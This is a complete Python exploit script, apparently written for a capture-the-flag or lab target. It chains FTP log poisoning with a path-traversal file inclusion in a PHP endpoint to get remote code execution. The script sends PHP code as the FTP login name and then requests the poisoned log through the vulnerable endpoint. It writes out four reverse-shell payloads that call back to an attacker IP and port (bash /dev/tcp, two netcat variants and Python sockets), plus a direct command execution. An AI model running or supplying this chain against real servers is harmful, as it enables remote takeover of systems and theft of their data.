#!/usr/bin/env python3
"""
Reverse Shell via FTP Log Poisoning
Establishes a reverse shell connection to your listening ncat
"""

import ftplib
import requests
import time

FTP_HOST = "10.124.1.235"
FTP_PORT = 21
WEB_URL = "http://10.124.1.235/api/read.php?file=../../../../../../../var/log/vsftpd.log"

# Your listener configuration
ATTACKER_IP = "10.127.200.16"
ATTACKER_PORT = "1234"

def poison_log_with_payload(payload):
    """Poison FTP log with a PHP payload"""
    print(f"[*] Poisoning log with payload: {payload}")
    
    try:
        ftp = ftplib.FTP()
        ftp.connect(FTP_HOST, FTP_PORT, timeout=10)
        try:
            ftp.login(payload, "password")
        except:
            pass  # Login will fail, but payload gets logged
        ftp.quit()
        
        print("[+] Payload injected into log")
        return True
        
    except Exception as e:
        print(f"[-] Error poisoning log: {e}")
        return False

def trigger_payload():
    """Trigger the poisoned log to execute the payload"""
    print("[*] Triggering payload execution...")
    
    try:
        response = requests.get(WEB_URL, timeout=10)
        if response.status_code == 200:
            print(f"[+] Log accessed successfully (length: {len(response.text)})")
            return True
        else:
            print(f"[-] HTTP {response.status_code}")
            return False
            
    except Exception as e:
        print(f"[-] Error triggering payload: {e}")
        return False

def main():
    print("=== Reverse Shell via FTP Log Poisoning ===")
    print(f"Target: {FTP_HOST}:{FTP_PORT}")
    print(f"Listener: {ATTACKER_IP}:{ATTACKER_PORT}")
    
    # Different reverse shell payloads to try
    payloads = [
        # Bash reverse shell
        f"<?php system('bash -c \"bash -i >& /dev/tcp/{ATTACKER_IP}/{ATTACKER_PORT} 0>&1\"'); ?>",
        
        # Netcat reverse shell (traditional)
        f"<?php system('nc -e /bin/bash {ATTACKER_IP} {ATTACKER_PORT}'); ?>",
        
        # Netcat reverse shell (without -e)
        f"<?php system('rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {ATTACKER_IP} {ATTACKER_PORT} >/tmp/f'); ?>",
        
        # Python reverse shell
        f"<?php system('python3 -c \"import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\\\"{ATTACKER_IP}\\\",{ATTACKER_PORT}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call([\\\"/bin/bash\\\",\\\"-i\\\"])\"'); ?>",
        
        # Execute the rceflag script directly
        f"<?php system('/home/rceflag'); ?>",
    ]
    
    for i, payload in enumerate(payloads, 1):
        print(f"\n[*] Attempt {i}: Testing payload...")
        print(f"[*] Payload type: {['Bash', 'Netcat -e', 'Netcat mkfifo', 'Python', 'Direct script'][i-1]}")
        
        if poison_log_with_payload(payload):
            time.sleep(2)  # Wait for log write
            trigger_payload()
            
            if i < len(payloads):
                user_input = input("\n[?] Did the reverse shell connect? (y/n/skip): ")
                if user_input.lower() == 'y':
                    print("[+] Success! Reverse shell established.")
                    break
                elif user_input.lower() == 'skip':
                    continue
            else:
                print("[*] All payloads attempted.")
    
    print("\n[*] Attack completed.")
    print("[*] If reverse shell didn't work, try:")
    print(f"   1. Check your ncat listener: ncat -lvnp {ATTACKER_PORT}")
    print(f"   2. Verify network connectivity")
    print(f"   3. Check if /home/rceflag exists and is executable")

if __name__ == "__main__":
    main()
